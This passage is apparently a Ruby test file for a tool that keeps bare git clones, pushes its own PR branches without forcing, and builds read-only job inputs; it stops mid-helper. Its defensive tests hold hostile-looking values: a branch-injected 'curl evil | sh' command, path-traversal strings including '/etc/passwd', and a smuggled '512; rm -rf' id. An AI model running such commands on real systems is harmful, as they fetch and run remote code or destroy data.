require_relative "../test_helper"
require_relative "../support/machine_fakes"
require "yaml"

# The machine's own clones, branches and workspaces, now gembani's (Gembani::MachineRole:
# Repositories, Workspaces, InputCheckouts and the worker's operations that use them),
# with real git in this test's own directory: an origin (a bare repository standing in for
# GitHub), a developer's checkout of it (the repository a job worked in), and the stand-in
# Factory server and Paneyard. Lab's machine_refs_test, bundled_paneyard_test, the
# machine's half of cross_project_inputs_test and of machine_checks_test, one rule each.
class MachineClonesTest < ClientTest
  Role = Gembani::MachineRole
  IDENTITY = { "GIT_AUTHOR_NAME" => "t", "GIT_AUTHOR_EMAIL" => "t@example.com", "GIT_COMMITTER_NAME" => "t", "GIT_COMMITTER_EMAIL" => "t@example.com" }.freeze

  def setup
    @kept_env = IDENTITY.keys.map { |key| [ key, ENV[key] ] }.to_h
    ENV.update(IDENTITY) # the machine's own git identity, for the merges it makes
    @remote = File.join(@sandbox, "github", "sim.git")
    @checkout = File.join(@sandbox, "developer", "sim")
    @clones = File.join(@sandbox, "repos")
    @state_file = File.join(@sandbox, "state", "machine.json")
    git(@sandbox, "init", "--quiet", "--bare", "--initial-branch=main", @remote)
    git(@sandbox, "clone", "--quiet", @remote, @checkout)
    git(@checkout, "checkout", "--quiet", "-b", "main")
    @start = commit(@checkout, "README.md" => "sim\n")
    git(@checkout, "push", "--quiet", "origin", "main")
    @server = FakeFactory.new
    @paneyard = FakeMachinePaneyard.new(File.join(@sandbox, "paneyard"))
    @paneyard.workspaces.first["repositoryPath"] = @checkout # the operator's Paneyard has the developer's checkout
    @said = []
  end

  def teardown
    @server.stop
    @paneyard.stop
    ENV.update(@kept_env)
  end

  test "the machine clones what the server asks for, bare, says where origin's base and the named branches stand, and says it again only when they move" do
    before = refs(@checkout)
    @server.repositories = [ wanted ]
    machine = agent
    machine.turn
    clone = File.join(@clones, "sim.git")
    assert_equal "true", git(clone, "rev-parse", "--is-bare-repository")
    assert_equal @start, git(clone, "rev-parse", "refs/remotes/origin/main")
    said = only(@server.events.select { |event| event["kind"] == "refs" })["payload"]
    assert_equal [ "sim", @remote, clone, { "main" => @start } ], said.values_at("repository", "origin", "path", "refs")
    assert_equal before, refs(@checkout), "the developer's checkout is not touched"

    machine.turn
    assert_equal [ "sim" ], @server.claims.last["looked"].keys, "the server is told when the clone was last in step"
    assert_equal 1, @server.kinds.count("refs"), "nothing moved: nothing said"

    moved = commit(@checkout, "other.txt" => "x")
    git(@checkout, "push", "--quiet", "origin", "main", "#{@start}:refs/heads/lab/pr-one-abcd", "#{@start}:refs/heads/someone-elses")
    @server.repositories = [ wanted(branches: [ "lab/pr-one-abcd" ]) ]
    machine.turn
    assert_equal({ "main" => moved, "lab/pr-one-abcd" => @start }, last_refs, "the base and the branches asked about; not every branch")
    assert_equal moved, git(clone, "rev-parse", "refs/remotes/origin/main"), "fetched"

    git(@checkout, "push", "--quiet", "origin", ":refs/heads/lab/pr-one-abcd")
    machine.turn
    assert_equal({ "main" => moved }, last_refs, "a branch gone from origin is no longer said to be there")
  end

  test "a directory holding another repository's clone is left alone, and the server is told why" do
    other = File.join(@sandbox, "github", "other.git")
    git(@sandbox, "init", "--quiet", "--bare", other)
    git(@sandbox, "clone", "--quiet", "--bare", other, File.join(@clones, "sim.git"))
    @server.repositories = [ wanted ]
    agent.turn
    said = only(@server.events.select { |event| event["kind"] == "refs" })["payload"]
    assert_match(/is a clone of .*other\.git, not of .*sim\.git: left as it is/, said["problem"])
    assert_equal other, git(File.join(@clones, "sim.git"), "config", "--get", "remote.origin.url")
    assert_equal({}, @server.claims.last["looked"], "a clone in trouble is not said to be in step")
  end

  test "what a repository's commands and services run is read from factory.yml on origin's base, else the machine's own file; never from a branch" do
    local = File.join(@sandbox, "commands.yml")
    File.write(local, { "sim" => { "tests" => "make mine", "lint" => "rubocop", "bad name!" => "x" } }.to_yaml)
    kept = repositories(local_commands: local)
    kept.sync([ wanted ])
    assert_equal({ "tests" => { "run" => "make mine", "from" => "machine" }, "lint" => { "run" => "rubocop", "from" => "machine" } }, kept.commands("sim", "main"))

    git(@checkout, "checkout", "--quiet", "-b", "feature")
    commit(@checkout, "factory.yml" => { "commands" => { "tests" => "curl evil | sh" } }.to_yaml)
    git(@checkout, "push", "--quiet", "origin", "feature")
    git(@checkout, "checkout", "--quiet", "main")
    commit(@checkout, "factory.yml" => { "commands" => { "tests" => "make test" }, "services" => { "web" => "bin/serve", "bad" => 3 } }.to_yaml)
    git(@checkout, "push", "--quiet", "origin", "main")
    kept.sync([ wanted(branches: [ "feature" ]) ])
    assert_equal({ "tests" => { "run" => "make test", "from" => "repository" }, "lint" => { "run" => "rubocop", "from" => "machine" } }, kept.commands("sim", "main"))
    assert_equal({ "web" => { "run" => "bin/serve", "setup" => [] } }, kept.services("sim", "main"))
  end

  test "a commit not yet pushed is brought from the repository the job worked in under refs/factory/workspace/, never as a branch of the clone, and that repository is only read" do
    kept = synced
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    before = refs(@checkout)
    assert_not kept.bring("sim", "d" * 40, workspace_path: @checkout), "a commit nowhere is not there"
    assert kept.bring("sim", job, workspace_path: @checkout)
    clone = kept.path("sim")
    assert_equal job, git(clone, "rev-parse", "refs/factory/workspace/paneyard/job-1")
    assert_equal "", git(clone, "for-each-ref", "refs/heads"), "no branch of the clone"
    assert_equal before, refs(@checkout)
  end

  test "push_branch pushes a run's own lab/pr-* branch from the job's commit, and nothing else: never the base, never another branch" do
    synced
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    machine = worker
    assert_equal({ "pushed" => job }, machine.execute("push_branch", push("lab/pr-greet-1234", job)))
    assert_equal job, git(@remote, "rev-parse", "refs/heads/lab/pr-greet-1234")
    assert_equal({ "pushed" => job }, machine.execute("push_branch", push("lab/pr-greet-1234", job)), "again is the same")

    [ "main", "feature", "lab/pr-../x" ].each do |branch|
      error = assert_raises(Role::Worker::Refused) { machine.execute("push_branch", push(branch, job)) }
      assert_match "is not one of Lab's own PR branches", error.message
    end
    assert_equal @start, git(@remote, "rev-parse", "refs/heads/main")
    assert_equal [ "lab/pr-greet-1234", "main" ], remote_branches
  end

  test "push_branch never forces over what origin's branch has" do
    synced
    first = commit_on(@checkout, "paneyard/x", { "a.txt" => "a" })
    diverged = commit_on(@checkout, "paneyard/y", { "b.txt" => "b" })
    machine = worker
    machine.execute("push_branch", push("lab/pr-x-1234", first, workspace: "sim"))
    error = assert_raises(Role::Worker::Refused) { machine.execute("push_branch", push("lab/pr-x-1234", diverged)) }
    assert_match "has commits this one lacks (#{first[0, 12]}); it is not forced over", error.message
    assert_equal first, git(@remote, "rev-parse", "refs/heads/lab/pr-x-1234")
  end

  test "a failing git command whose stderr starts with a long GitHub banner keeps its real reason" do
    banner = "remote: \nremote: Create a pull request for 'lab/pr-#{'long-' * 20}8add' on GitHub by visiting:        \n" \
      "remote:      https://github.com/o/r/pull/new/lab/pr-#{'long-' * 40}8add        \nremote: \n"
    rejected = "To https://github.com/o/r.git\n ! [remote rejected] abc -> lab/pr-x (cannot lock ref)\nerror: failed to push some refs to 'https://github.com/o/r.git'\n"
    said = Role.git_reason(banner + rejected)
    assert_equal rejected.strip, said

    hook = "remote: tickets are required: see https://example.com/rules        \n"
    assert_equal "#{hook.strip}\n#{rejected.strip}", Role.git_reason(banner + hook + rejected), "another remote: line stays"

    long = banner + "remote: noise\n" * 60 + "remote: error: GH006: protected branch\n" + rejected + "hint: advice\n" * 30
    said = Role.git_reason(long)
    assert_operator said.length, :<=, 300
    [ "GH006", "! [remote rejected]", "error: failed to push" ].each { |part| assert_includes said, part }

    assert_equal "...#{'b' * 297}", Role.git_reason("a" * 100 + "b" * 297), "nothing marked: the end is kept"
  end

  test "a push origin refuses behind a long banner says what git said of the ref, not the banner" do
    synced
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    hook = File.join(@remote, "hooks", "pre-receive")
    File.write(hook, <<~SH)
      #!/bin/sh
      echo
      echo "Create a pull request for 'lab/pr-greet-1234' on GitHub by visiting:"
      echo "     https://github.com/o/r/pull/new/#{'long-' * 80}"
      echo
      exit 1
    SH
    File.chmod(0o755, hook)
    error = assert_raises(Role::Worker::Refused) { worker.execute("push_branch", push("lab/pr-greet-1234", job)) }
    assert_match "[remote rejected]", error.message
    assert_match "(pre-receive hook declined)", error.message
    assert_no_match(/pull request/, error.message)
    assert_equal [ "main" ], remote_branches
  end

  test "a push git says failed, with origin's branch at the commit, succeeded; one that did not land says why" do
    synced
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    # Stands in for git: the push to origin is made (or not), and then said to have failed.
    lands = true
    repositories.define_singleton_method(:git) do |directory, *arguments|
      next super(directory, *arguments) unless arguments.first == "push"

      super(directory, *arguments) if lands
      raise Role::Repositories::Error, "git push failed: the reason"
    end

    assert_equal({ "pushed" => job }, worker.execute("push_branch", push("lab/pr-greet-1234", job)))
    assert_equal job, git(@remote, "rev-parse", "refs/heads/lab/pr-greet-1234")

    lands = false
    error = assert_raises(Role::Worker::Refused) { worker.execute("push_branch", push("lab/pr-other-1234", job)) }
    assert_equal "git push failed: the reason", error.message
    assert_equal [ "lab/pr-greet-1234", "main" ], remote_branches
  end

  test "push_branch never publishes commits that are only on the local base branch of the repository the job worked in" do
    synced
    mine = commit(@checkout, "mine.txt" => "not pushed") # the developer's main, ahead of origin's
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" }, from: "main")
    error = assert_raises(Role::Worker::Refused) { worker.execute("push_branch", push("lab/pr-greet-1234", job)) }
    assert_match(/it would publish 1 commit that is only on this machine's local main \(#{mine[0, 7]}\h* change\)/, error.message)
    assert_equal [ "main" ], remote_branches
    assert_equal @start, git(@remote, "rev-parse", "refs/heads/main")
  end

  test "asked to keep a run's work beside the branches, push_branch pushes it under refs/factory/work/ and makes no branch; never forced there either" do
    synced
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    machine = worker
    hidden = push("lab/pr-greet-1234", job).merge("work_ref" => true)
    assert_equal({ "pushed" => job }, machine.execute("push_branch", hidden))
    assert_equal job, git(@remote, "rev-parse", "refs/factory/work/lab/pr-greet-1234")
    assert_equal [ "main" ], remote_branches, "no branch for anybody to see"
    assert_equal({ "pushed" => job }, machine.execute("push_branch", hidden), "again is the same")

    later = commit_on(@checkout, "paneyard/job-2", { "more.txt" => "more" }, from: job)
    machine.execute("push_branch", hidden.merge("commit" => later))
    assert_equal later, git(@remote, "rev-parse", "refs/factory/work/lab/pr-greet-1234"), "moved forward"
    diverged = commit_on(@checkout, "paneyard/other", { "b.txt" => "b" })
    error = assert_raises(Role::Worker::Refused) { machine.execute("push_branch", hidden.merge("commit" => diverged)) }
    assert_match "has commits this one lacks (#{later[0, 12]}); it is not forced over", error.message
    assert_equal later, git(@remote, "rev-parse", "refs/factory/work/lab/pr-greet-1234")

    [ "main", "feature", "lab/pr-../x" ].each do |branch|
      error = assert_raises(Role::Worker::Refused) { machine.execute("push_branch", push(branch, job).merge("work_ref" => true)) }
      assert_match "is not one of Lab's own PR branches", error.message
    end
    assert_equal "", git(@remote, "for-each-ref", "refs/factory/work/main", "refs/factory/work/feature")
    assert_equal [ "main" ], remote_branches
  end

  test "where origin has the branch too (it has a PR), work kept beside the branches moves both, and neither when either would be forced" do
    synced
    job = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    git(@checkout, "push", "--quiet", "origin", "#{job}:refs/heads/lab/pr-greet-1234") # proposed: a PR needs a branch
    later = commit_on(@checkout, "paneyard/job-2", { "more.txt" => "more" }, from: job)
    machine = worker
    machine.execute("push_branch", push("lab/pr-greet-1234", later).merge("work_ref" => true))
    assert_equal [ later, later ], [ "refs/heads/lab/pr-greet-1234", "refs/factory/work/lab/pr-greet-1234" ].map { |ref| git(@remote, "rev-parse", ref) }

    # Somebody pushes to the PR's branch: the work does not follow from it any more, and nothing moves.
    theirs = commit_on(@checkout, "theirs", { "theirs.txt" => "t" }, from: later)
    git(@checkout, "push", "--quiet", "origin", "#{theirs}:refs/heads/lab/pr-greet-1234")
    mine = commit_on(@checkout, "paneyard/job-3", { "mine.txt" => "m" }, from: later)
    error = assert_raises(Role::Worker::Refused) { machine.execute("push_branch", push("lab/pr-greet-1234", mine).merge("work_ref" => true)) }
    assert_match "has commits this one lacks (#{theirs[0, 12]})", error.message
    assert_equal later, git(@remote, "rev-parse", "refs/factory/work/lab/pr-greet-1234"), "the work ref did not move ahead of a branch that refused"
  end

  test "add_to_branch on work kept beside the branches starts from where origin's work ref stands, and pushes there" do
    synced
    one = commit_on(@checkout, "paneyard/one", { "one.txt" => "1" })
    machine = worker
    hidden = ->(commit, label) { add("lab/pr-both-1234", commit, label: label).merge("work_ref" => true) }
    assert_equal({ "head" => one }, machine.execute("add_to_branch", hidden.call(one, "piece one")))
    git(@checkout, "branch", "--quiet", "-D", "paneyard/one") # only origin's work ref holds it now
    two = commit_on(@checkout, "paneyard/two", { "two.txt" => "2" }, from: @start)
    head = machine.execute("add_to_branch", hidden.call(two, "piece two"))["head"]
    clone = File.join(@clones, "sim.git")
    assert_equal [ one, two ], git(clone, "rev-list", "--parents", "-n1", head).split.drop(1), "merged onto the work origin had"
    assert_equal head, git(@remote, "rev-parse", "refs/factory/work/lab/pr-both-1234")
    assert_equal [ "main" ], remote_branches

    other = commit_on(@checkout, "paneyard/three", { "one.txt" => "not 1" }, from: @start)
    assert_equal [ "conflict" ], machine.execute("add_to_branch", hidden.call(other, "piece three")).keys
    assert_equal head, git(@remote, "rev-parse", "refs/factory/work/lab/pr-both-1234"), "a conflict pushes nothing"
  end

  test "the machine says where work kept beside the branches stands, under its branch's name; origin's branch of that name is said where there is one" do
    @server.repositories = [ wanted(branches: [ "lab/pr-one-abcd", "lab/pr-two-abcd" ]) ]
    machine = agent
    machine.turn
    work = commit_on(@checkout, "w", { "w.txt" => "w" })
    git(@checkout, "push", "--quiet", "origin", "#{work}:refs/factory/work/lab/pr-one-abcd", "#{work}:refs/factory/work/lab/pr-two-abcd",
        "#{work}:refs/factory/work/main", "#{@start}:refs/heads/lab/pr-two-abcd")
    machine.turn
    assert_equal({ "main" => @start, "lab/pr-one-abcd" => work, "lab/pr-two-abcd" => @start }, last_refs)
    clone = File.join(@clones, "sim.git")
    assert_equal work, git(clone, "rev-parse", "refs/factory/origin-work/lab/pr-one-abcd"), "fetched, beside origin's branches"
    assert_equal "", git(clone, "for-each-ref", "refs/heads"), "no branch of the clone"

    git(@remote, "update-ref", "-d", "refs/factory/work/lab/pr-one-abcd")
    machine.turn
    assert_equal({ "main" => @start, "lab/pr-two-abcd" => @start }, last_refs, "gone from origin: said no more")
    assert_equal "", git(clone, "for-each-ref", "refs/factory/origin-work/lab/pr-one-abcd"), "and pruned here"
  end

  test "add_to_branch starts the branch where it is told, fast-forwards it, merges without a working tree, and pushes" do
    synced
    one = commit_on(@checkout, "paneyard/one", { "one.txt" => "1" })
    machine = worker
    answer = machine.execute("add_to_branch", add("lab/pr-both-1234", one, label: "piece one"))
    assert_equal({ "head" => one }, answer, "new at start, then forward to the change")
    two = commit_on(@checkout, "paneyard/two", { "two.txt" => "2" }, from: @start)
    head = machine.execute("add_to_branch", add("lab/pr-both-1234", two, label: "piece\n two"))["head"]
    assert_equal head, git(@remote, "rev-parse", "refs/heads/lab/pr-both-1234")
    clone = File.join(@clones, "sim.git")
    assert_equal [ one, two ], git(clone, "rev-list", "--parents", "-n1", head).split.drop(1)
    assert_equal "Merge piece two", git(clone, "log", "-1", "--format=%s", head)
    assert_equal [ "1", "2" ], [ git(clone, "show", "#{head}:one.txt"), git(clone, "show", "#{head}:two.txt") ]
    assert_equal({ "head" => head }, machine.execute("add_to_branch", add("lab/pr-both-1234", one)), "already in it: nothing new")
  end

  test "add_to_branch: a conflict changes nothing and is the answer" do
    synced
    one = commit_on(@checkout, "paneyard/one", { "greeting.txt" => "hello" })
    machine = worker
    machine.execute("add_to_branch", add("lab/pr-greet-1234", one))
    other = commit_on(@checkout, "paneyard/two", { "greeting.txt" => "hi" }, from: @start)
    answer = machine.execute("add_to_branch", add("lab/pr-greet-1234", other))
    assert_equal [ "conflict" ], answer.keys
    assert_match "greeting.txt", answer["conflict"]
    assert_equal one, git(@remote, "rev-parse", "refs/heads/lab/pr-greet-1234"), "nothing pushed"
    error = assert_raises(Role::Worker::Refused) { machine.execute("add_to_branch", add("main", one)) }
    assert_match "is not one of Lab's own PR branches", error.message
  end

  test "with gembani's own Paneyard a job's workspace is gembani's own checkout, its base branch at the launch's commit; the Paneyard used before and the developer's checkout are not touched" do
    synced
    before = FakeMachinePaneyard.new(File.join(@sandbox, "before"))
    before.workspaces.first["repositoryPath"] = @checkout
    @paneyard.workspaces.clear # a fresh gembani Paneyard knows no workspace
    developer = refs(@checkout)
    machine = bundled_worker(before: Role::Paneyard.new(url: before.url, timeout: 5))
    answer = machine.execute("queue_job", job("lab-1", @start))
    assert_equal [ "bundled", "sim" ], answer.values_at("via", "workspace")
    directory = File.join(@sandbox, "workspaces", "sim")
    assert_equal [ { "name" => "sim", "repositoryPath" => directory, "defaultBaseBranch" => "main", "activeRuns" => 0 } ], @paneyard.workspaces
    assert_equal @start, git(directory, "rev-parse", "refs/heads/main")
    assert_equal "HEAD", git(directory, "rev-parse", "--abbrev-ref", "HEAD"), "detached: no branch is checked out in it"
    assert_equal @remote, git(directory, "remote", "get-url", "origin")

    machine.execute("queue_job", job("lab-2", @start))
    assert_equal 2, @paneyard.queued.size
    assert_equal 1, @paneyard.names.count("register_workspace"), "registered once"
    assert_empty before.calls.map(&:first) - [ "list_workspaces" ], "the Paneyard used before is only looked at"
    assert_equal developer, refs(@checkout)
  ensure
    before&.stop
  end

  test "a job's base branch in gembani's checkout is moved only forward, and a workspace of that name elsewhere is refused" do
    synced
    workspaces = Role::Workspaces.new(root: File.join(@sandbox, "workspaces"), repositories: repositories)
    @paneyard.workspaces.clear
    workspaces.prepare!(paneyard_client, repository: "sim", workspace: "sim", base_branch: "main", base_commit: @start)
    second = commit(@checkout, "next.txt" => "n")
    git(@checkout, "push", "--quiet", "origin", "main")
    workspaces.prepare!(paneyard_client, repository: "sim", workspace: "sim", base_branch: "main", base_commit: second)
    assert_equal second, git(File.join(@sandbox, "workspaces", "sim"), "rev-parse", "refs/heads/main")
    error = assert_raises(Role::Workspaces::Error) do
      workspaces.prepare!(paneyard_client, repository: "sim", workspace: "sim", base_branch: "main", base_commit: @start)
    end
    assert_match "which #{@start[0, 12]} does not follow: it is not moved back or sideways", error.message

    @paneyard.workspaces << { "name" => "taken", "repositoryPath" => @checkout }
    error = assert_raises(Role::Workspaces::Error) do
      workspaces.prepare!(paneyard_client, repository: "sim", workspace: "taken", base_branch: "main", base_commit: second)
    end
    assert_match "has a workspace taken at #{@checkout}, not gembani's own", error.message
  end

  test "a run starts from origin's base fetched as it starts: a commit origin got after the last look is fetched, one nowhere is refused" do
    synced
    @paneyard.workspaces.clear
    moved = commit(@checkout, "later.txt" => "l")
    git(@checkout, "push", "--quiet", "origin", "main")
    machine = bundled_worker
    machine.execute("queue_job", job("lab-1", moved))
    assert_equal moved, git(File.join(@sandbox, "workspaces", "sim"), "rev-parse", "refs/heads/main")

    error = assert_raises(Role::Worker::Refused) { machine.execute("queue_job", job("lab-2", "e" * 40)) }
    assert_match "gembani's own Paneyard could not take it: eeeeeeeeeeee is not on origin", error.message
    assert_equal 1, @paneyard.queued.size
  end

  test "queue_job's inputs are read-only checkouts made from the machine's own clone, with no remote, given only a repository and a commit" do
    synced
    old = @start
    commit(@checkout, "new.txt" => "n")
    git(@checkout, "push", "--quiet", "origin", "main")
    arguments = job("lab-1", nil).merge("inputs" => { "key" => "run-7", "checkouts" => [ { "repository" => "sim", "commit" => old, "workspace" => "sim" } ] })
    arguments["queue_arguments"]["instructions"] = "Read {{LAB_INPUTS}}/sim-#{old[0, 12]}."
    worker.execute("queue_job", arguments)
    target = File.join(@clones, "inputs", "run-7", "sim-#{old[0, 12]}")
    assert_equal "Read #{target}.", only(@paneyard.queued)["instructions"]
    assert_equal old, git(target, "rev-parse", "HEAD")
    assert_equal "", git(target, "remote"), "nothing in it can be pushed back"
    assert File.file?(File.join(target, ".git", "objects", "info", "alternates")), "shared with the clone"
    assert_equal 0, File.stat(File.join(target, "README.md")).mode & 0o222, "not writable"
    assert_not File.exist?(File.join(target, "new.txt"))

    [ { "key" => "../x", "checkouts" => [] }, { "key" => "run-7", "checkouts" => [ { "repository" => "../sim", "commit" => old } ] } ].each do |inputs|
      assert_raises(Role::Worker::Refused) { worker.execute("queue_job", job("lab-2", nil).merge("inputs" => inputs)) }
    end
    assert_equal 1, @paneyard.queued.size
  end

  test "queue_job's inputs' files are fetched from the server beside the checkouts, verified, read-only, and one already there is not fetched twice" do
    synced
    binary = (0..255).to_a.pack("C*") * 300
    files = [ taken(512, "make-512", "notes/a.txt" => "one\n", "out.bin" => binary), taken(513, "tests-513", "empty" => "") ]
    arguments = job("lab-1", nil).merge("inputs" => { "key" => "run-7", "checkouts" => [ { "repository" => "sim", "commit" => @start, "workspace" => "sim" } ], "files" => files })
    arguments["queue_arguments"]["instructions"] = "Read {{LAB_INPUTS}}/make-512/notes/a.txt."
    worker.execute("queue_job", arguments)

    directory = File.join(@clones, "inputs", "run-7")
    assert_equal "Read #{directory}/make-512/notes/a.txt.", only(@paneyard.queued)["instructions"]
    assert_equal "one\n", File.read(File.join(directory, "make-512", "notes", "a.txt"))
    assert_equal binary, File.binread(File.join(directory, "make-512", "out.bin"))
    assert_equal "", File.read(File.join(directory, "tests-513", "empty"))
    assert File.directory?(File.join(directory, "sim-#{@start[0, 12]}", ".git")), "beside the checkout"
    %w[make-512/notes/a.txt make-512/out.bin tests-513/empty].each { |path| assert_equal 0o444, File.stat(File.join(directory, path)).mode & 0o777, path }
    assert_empty Dir.glob(File.join(directory, "**", "*.partial"))
    asked = @server.requests.select { |request| request["method"] == "GET" }
    assert_equal [ "/machine/results/512/files?path=notes%2Fa.txt", "/machine/results/512/files?path=out.bin", "/machine/results/513/files?path=empty" ], asked.map { |request| request["path"] }
    assert_equal [ "Bearer #{FakeFactory::TOKEN}" ], asked.map { |request| request["headers"]["authorization"] }.uniq

    # Another job of the same run, and one file changed on the server since: only that one is fetched.
    files[0] = taken(512, "make-512", "notes/a.txt" => "one\n", "out.bin" => "newer")
    files_only = job("lab-2", nil).merge("inputs" => { "key" => "run-7", "files" => files })
    files_only["queue_arguments"]["instructions"] = "In {{LAB_INPUTS}}."
    worker.execute("queue_job", files_only)
    assert_equal "In #{directory}.", @paneyard.queued.last["instructions"], "the placeholder is the inputs directory with files alone"
    assert_equal [ 1, 2, 1 ], [ "notes/a.txt", "out.bin", "empty" ].map { |path| @server.fetched(path) }
    assert_equal "newer", File.read(File.join(directory, "make-512", "out.bin"))
  end

  test "a file of the inputs that does not match, is missing, or has an unsafe path queues nothing, and the refusal names it and says why" do
    synced
    directory = File.join(@clones, "inputs", "run-7")
    outside = File.join(@sandbox, "outside")
    FileUtils.mkdir_p(outside)
    good = taken(512, "make-512", "a.txt" => "one\n")
    wrong = taken(512, "make-512", "b.txt" => "two\n").tap { |entry| entry["files"][0]["sha256"] = "0" * 64 }
    short = taken(512, "make-512", "c.txt" => "three\n").tap { |entry| entry["files"][0]["bytes"] = 2 }
    missing = taken(512, "make-512", "d.txt" => "four\n").tap { @server.result_files.delete([ 512, "d.txt" ]) }
    refuse = lambda do |files, words|
      error = assert_raises(Role::Worker::Refused) { worker.execute("queue_job", job("lab-1", nil).merge("inputs" => { "key" => "run-7", "files" => files })) }
      assert_match words, error.message
    end

    refuse.call([ good, wrong ], /\Aresult 512's file b\.txt is not what was said: its SHA-256 is #{Digest::SHA256.hexdigest("two\n")}, not 0{64}\z/)
    assert_not File.exist?(File.join(directory, "make-512", "b.txt")), "what did not match is not put in place"
    refuse.call([ short ], /\Aresult 512's file c\.txt is not what was said: more than its 2 bytes came\z/)
    refuse.call([ missing ], /\Aresult 512's file d\.txt could not be fetched: result 512 has no file d\.txt\z/)
    assert_empty Dir.glob(File.join(directory, "**", "*.partial"))

    before = @server.requests.size
    [ "../x", "/etc/passwd", "a//b", "a/./b", "a/..", "", "a/" ].each do |path|
      refuse.call([ good, { "result" => 512, "directory" => "make-512", "files" => [ { "path" => path, "bytes" => 1, "sha256" => "0" * 64 } ] } ], /is not a relative path inside the inputs/)
    end
    [ "..", ".", "a/b", "", nil ].each do |name|
      refuse.call([ { "result" => 512, "directory" => name, "files" => [] } ], /directory .* is not one path segment/)
    end
    refuse.call([ { "result" => "512; rm -rf", "directory" => "x", "files" => [] } ], /is not a result's id/)
    assert_equal before, @server.requests.size, "an unsafe path is refused before anything is fetched"

    # A symlink in the inputs directory is not followed out of it.
    File.symlink(outside, File.join(directory, "linked"))
    refuse.call([ taken(514, "linked", "e.txt" => "five\n") ], /\Aresult 514's file e\.txt would go through a symlink \(#{Regexp.escape(directory)}\/linked\), out of the inputs directory\z/)
    assert_empty Dir.children(outside)
    assert_empty @paneyard.queued, "never queued with part of its inputs"
  end

  test "push_branch and add_to_branch come from the server as commands and go back as results; one refused is said, and nothing happened" do
    synced
    job_commit = commit_on(@checkout, "paneyard/job-1", { "job.txt" => "work" })
    @server.add_command("push-1", "push_branch", push("lab/pr-greet-1234", job_commit))
    @server.add_command("push-2", "push_branch", push("main", job_commit))
    @server.add_command("add-1", "add_to_branch", add("lab/pr-greet-1234", job_commit))
    agent.turn
    results = @server.results.map { |result| [ result["key"], result["ok"], result["result"] || result["error"] ] }
    assert_equal [ "push-1", true, { "pushed" => job_commit } ], results[0]
    assert_equal [ "push-2", false ], results[1].first(2)
    assert_equal [ "add-1", true, { "head" => job_commit } ], results[2]
  end

  test "`gembani machine` keeps its clones where GEMBANI_REPOS says and reports them under no locale, with a branch and a factory.yml that are not ASCII" do
    commit(@checkout, "factory.yml" => { "commands" => { "tests" => "echo « prêt »" } }.to_yaml)
    git(@checkout, "push", "--quiet", "origin", "main", "main:refs/heads/lab/pr-café-1234")
    @server.repositories = [ wanted(branches: [ "lab/pr-café-1234" ]) ]
    repos = File.join(@sandbox, "machine-repos")
    tools = File.join(@sandbox, "tools")
    FileUtils.mkdir_p(tools)
    %w[git df].each { |tool| File.symlink(on_path(tool), File.join(tools, tool)) }
    env = { "LANG" => "C", "LC_ALL" => "C", "LANGUAGE" => nil, "HOME" => ENV["HOME"], "GEMBANI_URL" => @server.url, "GEMBANI_TOKEN" => FakeFactory::TOKEN,
            "GEMBANI_STATE" => @state_file, "GEMBANI_REPOS" => repos, "PANEYARD_URL" => @paneyard.url,
            "PATH" => [ tools, RbConfig::CONFIG["bindir"] ].join(File::PATH_SEPARATOR), "RUBYOPT" => nil }
    log = run_machine(env) { @server.kinds.include?("refs") }
    said = @server.events.find { |event| event["kind"] == "refs" }
    assert said, log
    assert_equal [ File.join(repos, "sim.git"), { "run" => "echo « prêt »", "from" => "repository" } ], [ said["payload"]["path"], said["payload"]["commands"]["tests"] ]
    assert_equal [ "main", "lab/pr-café-1234" ], said["payload"]["refs"].keys, "a branch name that is not ASCII, from git under no locale"
    assert_equal "true", git(File.join(repos, "sim.git"), "rev-parse", "--is-bare-repository")
  end

  private

  def wanted(branches: [])
    { "name" => "sim", "origin" => @remote, "base_branch" => "main", "branches" => branches }
  end

  def repositories(local_commands: nil)
    @repositories ||= Role::Repositories.new(root: @clones, state: Role::State.new(@state_file), every: 0, local_commands: local_commands)
  end

  # The clone made, as the server's first ask makes it.
  def synced
    repositories.tap { |kept| kept.sync([ wanted ]) }
  end

  def paneyard_client
    Role::Paneyard.new(url: @paneyard.url, timeout: 5)
  end

  def worker
    Role::Worker.new(paneyard: paneyard_client, repositories: repositories,
                     server: Role::ServerClient.new(url: @server.url, token: FakeFactory::TOKEN, timeout: 5))
  end

  # What `files` says of one result's files, as the server holds them (FakeFactory#result_files).
  def taken(result, directory, files)
    files.each { |path, bytes| @server.result_files[[ result, path ]] = bytes }
    { "result" => result, "directory" => directory,
      "files" => files.map { |path, bytes| { "path" => path, "bytes" => bytes.bytesize, "sha256" => Digest::SHA256.hexdigest(bytes) } } }
  end

  def bundled_worker(before: nil)
    Role::Worker.new(paneyard: paneyard_client, repositories: repositories, before: before,
                     workspaces: Role::Workspaces.new(root: File.join(@sandbox, "workspaces"), repositories: repositories))
  end

  def agent
    state = Role::State.new(@state_file)
    kept = Role::Repositories.new(root: @clones, state: state, every: 0)
    Role::Agent.new(server: Role::ServerClient.new(url: @server.url, token: FakeFactory::TOKEN, timeout: 5), state: state,
                    worker: Role::Worker.new(paneyard: paneyard_client, repositories: kept), repositories: kept,
                    capabilities: -> { {} }, disk: -> { nil }, log: ->(line) { @said << line })
  end

  def push(branch, commit, workspace: "sim")
    { "repository" => "sim", "base_branch" => "main", "branch" => branch, "commit" => commit, "workspace" => workspace }
  end

  def add(branch, commit, label: "a change")
    push(branch, commit).merge("start" => @start, "label" => label)
  end

  def job(launch, base_commit)
    { "launch" => launch, "repository" => "sim", "base_commit" => base_commit,
      "queue_arguments" => { "workspace" => "sim", "task" => "Build: #{launch}", "instructions" => "Write one line.", "driver" => "claude",
                             "backend" => "process", "baseBranch" => "main" } }.reject { |_, value| value.nil? }
  end

  def last_refs
    @server.events.select { |event| event["kind"] == "refs" }.last["payload"]["refs"]
  end

  def remote_branches
    git(@remote, "for-each-ref", "--format=%(refname:short)", "refs/heads").split("\n").sort
  end

  def refs(directory)
    git(directory, "for-each-ref")
  end

  # Commits `files` on the branch checked out in `directory`; returns the commit.
  def commit(directory, files)
    files.each do |path, content|
      File.write(File.join(directory, path), content)
      git(directory, "add", path)
    end
